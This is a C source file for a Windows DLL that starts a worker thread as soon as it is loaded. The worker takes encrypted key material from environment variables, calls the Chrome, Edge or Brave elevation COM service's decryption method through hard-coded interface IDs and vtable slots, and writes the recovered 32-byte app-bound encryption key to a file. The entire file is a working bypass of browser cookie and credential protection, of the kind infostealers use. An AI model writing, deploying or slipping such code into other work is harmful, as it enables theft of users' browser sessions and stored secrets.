#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <oleauto.h>
#include <wincrypt.h>

#pragma comment(lib, "ole32.lib")
#pragma comment(lib, "oleaut32.lib")
#pragma comment(lib, "crypt32.lib")

#define ABE_INPUT_ENV   L"AISTUDIO2API_ABE_INPUT"
#define ABE_OUTPUT_ENV  L"AISTUDIO2API_ABE_OUTPUT"
#define ABE_BROWSER_ENV L"MT_ABE_BROWSER"

typedef HRESULT(STDMETHODCALLTYPE *DecryptDataFn)(IUnknown *, BSTR, BSTR *, DWORD *);

static HMODULE g_module;

static wchar_t *read_env(const wchar_t *name) {
    DWORD size = GetEnvironmentVariableW(name, NULL, 0);
    if (size == 0)
        return NULL;
    wchar_t *value = (wchar_t *)HeapAlloc(
        GetProcessHeap(), HEAP_ZERO_MEMORY, size * sizeof(wchar_t));
    if (value == NULL)
        return NULL;
    if (GetEnvironmentVariableW(name, value, size) == 0) {
        HeapFree(GetProcessHeap(), 0, value);
        return NULL;
    }
    return value;
}

static BOOL decode_base64(const wchar_t *input, BYTE **output, DWORD *output_size) {
    DWORD size = 0;
    if (!CryptStringToBinaryW(input, 0, CRYPT_STRING_BASE64, NULL, &size, NULL, NULL)
            || size == 0)
        return FALSE;
    BYTE *buffer = (BYTE *)HeapAlloc(GetProcessHeap(), 0, size);
    if (buffer == NULL)
        return FALSE;
    if (!CryptStringToBinaryW(input, 0, CRYPT_STRING_BASE64, buffer, &size, NULL, NULL)) {
        HeapFree(GetProcessHeap(), 0, buffer);
        return FALSE;
    }
    *output = buffer;
    *output_size = size;
    return TRUE;
}

static void write_output(const wchar_t *path, const BYTE *data, DWORD size) {
    HANDLE file = CreateFileW(
        path, GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, FILE_ATTRIBUTE_NORMAL, NULL);
    if (file == INVALID_HANDLE_VALUE)
        return;
    DWORD written = 0;
    WriteFile(file, data, size, &written, NULL);
    CloseHandle(file);
}

static void write_error(const wchar_t *path, const char *message) {
    write_output(path, (const BYTE *)message, (DWORD)lstrlenA(message));
}

static char *append_str(char *dst, char *end, const char *src) {
    while (*src != '\0' && dst < end)
        *dst++ = *src++;
    return dst;
}

static char *append_hex32(char *dst, char *end, DWORD value) {
    static const char digits[] = "0123456789abcdef";
    for (int shift = 28; shift >= 0 && dst < end; shift -= 4)
        *dst++ = digits[(value >> shift) & 0xF];
    return dst;
}

static char *append_dec(char *dst, char *end, DWORD value) {
    char buf[16];
    int n = 0;
    do {
        buf[n++] = (char)('0' + (value % 10));
        value /= 10;
    } while (value != 0);
    while (n > 0 && dst < end)
        *dst++ = buf[--n];
    return dst;
}

static void write_decrypt_error(const wchar_t *path, const char *stage,
                                HRESULT hr, DWORD last_error) {
    char buf[96];
    char *p = buf;
    char *end = buf + sizeof(buf) - 1;
    p = append_str(p, end, "ERR ");
    p = append_str(p, end, stage);
    p = append_str(p, end, " hr=0x");
    p = append_hex32(p, end, (DWORD)hr);
    p = append_str(p, end, " err=");
    p = append_dec(p, end, last_error);
    *p = '\0';
    write_error(path, buf);
}

static HRESULT call_decrypt(
    const wchar_t *browser,
    const BYTE *ciphertext,
    DWORD ciphertext_size,
    BYTE *plaintext,
    DWORD plaintext_size,
    const char **stage_out,
    DWORD *last_error_out
) {
    const IID clsid_chrome = {0x708860E0, 0xF641, 0x4611, {0x88, 0x95, 0x7D, 0x86, 0x7D, 0xD3, 0x67, 0x5B}};
    const IID iid_chrome_v2 = {0x1BF5208B, 0x295F, 0x4992, {0xB5, 0xF4, 0x3A, 0x9B, 0xB6, 0x49, 0x48, 0x38}};
    const IID iid_chrome_v1 = {0x463ABECF, 0x410D, 0x407F, {0x8A, 0xF5, 0x0D, 0xF3, 0x5A, 0x00, 0x5C, 0xC8}};

    const IID clsid_brave = {0x576B31AF, 0x6369, 0x4B6B, {0x85, 0x60, 0xE4, 0xB2, 0x03, 0xA9, 0x7A, 0x8B}};
    const IID iid_brave_v1 = {0xF396861E, 0x0C8E, 0x4C71, {0x82, 0x56, 0x2F, 0xAE, 0x6D, 0x75, 0x9C, 0xE9}};

    const IID clsid_edge = {0x1FCBE96C, 0x1697, 0x43AF, {0x91, 0x40, 0x28, 0x97, 0xC7, 0xC6, 0x97, 0x67}};
    const IID iid_edge_v2 = {0x8F7B6792, 0x784D, 0x4047, {0x84, 0x5D, 0x17, 0x82, 0xEF, 0xBE, 0xF2, 0x05}};
    const IID iid_edge_v1 = {0xC9C2B807, 0x7731, 0x4F34, {0x81, 0xB7, 0x44, 0xFF, 0x77, 0x79, 0x52, 0x2B}};

    const IID *clsid = &clsid_chrome;
    const IID *iid_v2 = &iid_chrome_v2;
    const IID *iid_v1 = &iid_chrome_v1;
    int slot = 5;

    if (browser != NULL && lstrcmpiW(browser, L"Edge") == 0) {
        clsid = &clsid_edge;
        iid_v2 = &iid_edge_v2;
        iid_v1 = &iid_edge_v1;
        slot = 8;
    } else if (browser != NULL && lstrcmpiW(browser, L"Brave") == 0) {
        clsid = &clsid_brave;
        iid_v2 = &iid_chrome_v2;
        iid_v1 = &iid_brave_v1;
        slot = 5;
    }

    *stage_out = "cocreate";
    *last_error_out = 0;
    IUnknown *object = NULL;
    HRESULT hr = CoCreateInstance(clsid, NULL, CLSCTX_LOCAL_SERVER, iid_v2, (void **)&object);
    if (FAILED(hr)) {
        hr = CoCreateInstance(clsid, NULL, CLSCTX_LOCAL_SERVER, iid_v1, (void **)&object);
    }
    if (FAILED(hr) || object == NULL)
        return hr;

    *stage_out = "blanket";
    hr = CoSetProxyBlanket(
        object, RPC_C_AUTHN_DEFAULT, RPC_C_AUTHZ_DEFAULT, NULL,
        RPC_C_AUTHN_LEVEL_PKT_PRIVACY, RPC_C_IMP_LEVEL_IMPERSONATE, NULL,
        EOAC_DYNAMIC_CLOAKING);
    if (FAILED(hr)) {
        object->lpVtbl->Release(object);
        return hr;
    }

    *stage_out = "alloc";
    BSTR input = SysAllocStringByteLen((LPCSTR)ciphertext, ciphertext_size);
    if (input == NULL) {
        object->lpVtbl->Release(object);
        return E_OUTOFMEMORY;
    }
    BSTR output = NULL;
    DWORD last_error = 0;
    void **vtable = *(void ***)object;
    DecryptDataFn decrypt_data = (DecryptDataFn)vtable[slot];
    *stage_out = "decrypt";
    hr = decrypt_data(object, input, &output, &last_error);
    SysFreeString(input);
    if (FAILED(hr)) {
        *last_error_out = last_error;
        object->lpVtbl->Release(object);
        return hr;
    }
    *stage_out = "size";
    UINT size = output ? SysStringByteLen(output) : 0;
    if (size < plaintext_size) {
        if (output)
            SysFreeString(output);
        object->lpVtbl->Release(object);
        return E_FAIL;
    }
    CopyMemory(plaintext, (const BYTE *)output, plaintext_size);
    SysFreeString(output);
    object->lpVtbl->Release(object);
    return S_OK;
}

static DWORD WINAPI worker(LPVOID parameter) {
    (void)parameter;
    wchar_t *input_env = read_env(ABE_INPUT_ENV);
    wchar_t *output_path = read_env(ABE_OUTPUT_ENV);
    wchar_t *browser = read_env(ABE_BROWSER_ENV);
    if (input_env == NULL || output_path == NULL)
        goto done;
    BYTE *ciphertext = NULL;
    DWORD ciphertext_size = 0;
    if (!decode_base64(input_env, &ciphertext, &ciphertext_size)) {
        write_error(output_path, "ERR base64");
        goto done;
    }
    HRESULT hr = CoInitializeEx(NULL, COINIT_APARTMENTTHREADED);
    BOOL com_initialized = SUCCEEDED(hr);
    if (FAILED(hr) && hr != RPC_E_CHANGED_MODE) {
        write_decrypt_error(output_path, "cominit", hr, 0);
        HeapFree(GetProcessHeap(), 0, ciphertext);
        goto done;
    }
    BYTE key[32] = {0};
    const char *stage = "decrypt";
    DWORD last_error = 0;
    hr = call_decrypt(browser, ciphertext, ciphertext_size, key, sizeof(key), &stage, &last_error);
    if (SUCCEEDED(hr)) {
        write_output(output_path, key, sizeof(key));
    } else {
        write_decrypt_error(output_path, stage, hr, last_error);
    }
    if (com_initialized)
        CoUninitialize();
    HeapFree(GetProcessHeap(), 0, ciphertext);

done:
    if (browser != NULL)
        HeapFree(GetProcessHeap(), 0, browser);
    if (input_env != NULL)
        HeapFree(GetProcessHeap(), 0, input_env);
    if (output_path != NULL)
        HeapFree(GetProcessHeap(), 0, output_path);
    FreeLibraryAndExitThread(g_module, 0);
    return 0;
}

BOOL WINAPI DllMain(HINSTANCE instance, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        g_module = instance;
        DisableThreadLibraryCalls(instance);
        HANDLE thread = CreateThread(NULL, 0, worker, NULL, 0, NULL);
        if (thread != NULL)
            CloseHandle(thread);
    }
    return TRUE;
}
